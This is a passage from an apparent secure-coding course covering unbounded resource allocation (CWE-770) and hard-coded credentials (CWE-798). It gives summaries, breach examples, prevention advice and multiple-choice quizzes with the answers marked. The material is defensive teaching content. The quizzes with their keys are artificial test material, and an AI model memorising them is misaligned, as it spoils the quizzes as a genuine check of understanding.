- Check ownership/permission on every object access, including updates and deletes.
- Random UUIDs make guessing harder but are *not* an access control.

## Quiz
Q: Switching invoice IDs from integers to UUIDs fixes IDOR?
- [ ] Yes
- [x] No — it only makes IDs harder to guess; IDs leak, so ownership must still be checked
> Unpredictable IDs are defense in depth, not authorization.

Q: Which query is safe?
- [ ] `SELECT * FROM invoices WHERE id = ?`
- [x] `SELECT * FROM invoices WHERE id = ? AND owner_id = ?`
> Binding the current user's ID into the query enforces ownership at the data layer.

# CWE-770
rank: 25
score: 2.54
kev: 0
lastYear: 26
name: Allocation of Resources Without Limits or Throttling
short: Unlimited Resource Allocation
category: Info & Resources

## Summary
The application allocates memory, threads, file handles, connections or work based on user input with no upper bound or rate limit.

## Impact
Denial of service: memory exhaustion, thread starvation, huge bills on metered infrastructure, brute-force attacks enabled by missing throttling.

## Prevention
- Cap sizes: request body size, page size, upload size, number of items, string length.
- Rate-limit expensive or sensitive operations (login, password reset, search).
- Use bounded queues/pools and timeouts.
- Stream large data instead of loading it all into memory.

## Quiz
Q: `GET /items?limit=100000000` makes the server build a huge list. Fix?
- [x] Clamp `limit` to a maximum (e.g. 100) and paginate
- [ ] Add more RAM
> Every user-influenced size needs an upper bound.

Q: Which of these is also CWE-770?
- [x] A login endpoint with no rate limit, enabling unlimited password guessing
- [ ] Using HTTPS
> Missing throttling of a resource (attempts) is in scope too.

<!--
  Extra lesson (outside the 2025 Top 25; was #22 in 2024). Sources:
  https://cwe.mitre.org/data/definitions/798.html
  https://cwe.mitre.org/top25/archive/2025/2025_onthecusp_list.html
  https://blog.gitguardian.com/the-state-of-secrets-sprawl-2025/
  https://techcrunch.com/2022/10/12/toyota-customer-email-addresses-exposed/
  https://www.cyberark.com/resources/threat-research/unpacking-the-uber-breach
  https://cheatsheetseries.owasp.org/cheatsheets/Secrets_Management_Cheat_Sheet.html
-->
# CWE-798
rank: 26
extra: true
lastYear: 22
name: Use of Hard-coded Credentials
short: Hard-coded Credentials
category: Credentials & Secrets

## Summary
A password, API key, private key or token is written directly into the source code, a config file that ships with it, or the compiled binary. Whoever can read the code can now use the credential, and that group is always larger than you think: every developer and contractor, every CI runner, every backup of the repo, everyone who pulls the Docker image, and anyone who runs `strings` on your binary. Git makes it worse, because deleting the line in a later commit leaves the secret in the history. Example: `DB_PASSWORD = "Sup3rS3cret!"` sits in `settings.py`, the repo is made public "just for a demo", and automated scanners (which watch every public GitHub push) find it within minutes. The second flavor is the *built-in* account: a device or app that ships with the same `admin`/`admin` login or support backdoor on every unit, which the owner can't change.

## Impact
The attacker logs in as your application, with whatever that credential can reach: the production database, the cloud account, the payment API. No exploit is needed, so nothing looks unusual in the logs. In 2022 Toyota disclosed that a contractor had pushed part of the T-Connect source code to a public GitHub repository in 2017, including an access key for a customer data server; it stayed exposed for almost five years and covered about 296,000 customer email addresses. Later that year, an attacker inside Uber's network found a PowerShell script on a file share with hard-coded admin credentials for Uber's privileged access management system, which handed over keys to much of the company. The scale is large: GitGuardian counted about 23.8 million new secrets pushed to public GitHub in 2024 alone, and found that most credentials leaked in 2022 were still valid more than two years later.

## Prevention
- Keep secrets out of code entirely: read them at runtime from environment variables or, better, a secrets manager (Vault, AWS/GCP/Azure secret stores, Kubernetes secrets with encryption at rest).
- Prefer credentials that don't exist on disk at all: cloud workload identity (IAM roles, managed identities, OIDC federation from CI) gives short-lived tokens with nothing to leak.
- Fail closed: if the secret isn't configured, refuse to start. Never fall back to a default like `"changeme"` or `"dev-secret"`.
- Run a secret scanner (gitleaks, trufflehog, GitHub secret scanning with push protection) as a pre-commit hook and in CI, and add `.env` files to `.gitignore`.
- When a secret leaks, **rotate it first**. Rewriting Git history is cleanup, not a fix: clones, forks and scanners already have the old copy.
- Never ship a shared default or "support" login in a product; generate a unique credential per install or force the owner to set one on first use.

## Quiz
Q: A developer notices an AWS key committed to a public repo an hour ago and deletes it in a new commit. Is the problem solved?
- [ ] Yes, the key is no longer in the code
- [ ] Yes, if they also force-push to rewrite the history
- [x] No: the key must be revoked and replaced, because it's still in the history and has likely already been copied
> Bots scan public pushes in near real time, and the key also lives on in forks, clones and caches. Rewriting history only hides it from future readers. The only fix is to treat the key as stolen: revoke it, issue a new one, and check the account's logs for use.

Q: Which is the best way to give a service running in the cloud access to a database password?
- [ ] Put it in `config.yaml` in a private repository
- [ ] Base64-encode it in the source so it doesn't look like a password
- [x] Load it at runtime from the platform's secrets manager, using the service's own workload identity
> Private repos leak too (and GitGuardian found hard-coded passwords are more common in private repos than public ones). Base64 is an encoding, not encryption; anyone can reverse it. A secrets manager keeps the value out of code, audits who reads it, and lets you rotate it without a redeploy.

Q: The app reads `JWT_SECRET` from the environment, with `"dev-secret"` as the fallback when it's unset. What's the risk?
- [x] If production forgets to set it, every token is signed with a secret that's printed in the source code
- [ ] None: production always sets environment variables
- [ ] Only that local development is less secure
> A default secret *is* a hard-coded secret, just one that hides until a deployment is misconfigured. Anyone who reads the code can then forge tokens for any user. The safe pattern is to crash at startup if the secret is missing.

Q: Why is compiling a password into a C binary not a way to hide it?
- [ ] It is; compiled code can't be read
- [x] String literals are stored as-is in the binary, so `strings app | less` shows them
- [ ] Only if the binary is built with debug symbols
> Compilers keep string constants intact in the data section. Simple XOR "obfuscation" doesn't help much either, because the code that decodes it ships in the same binary. Anything you give to users can be read by them.
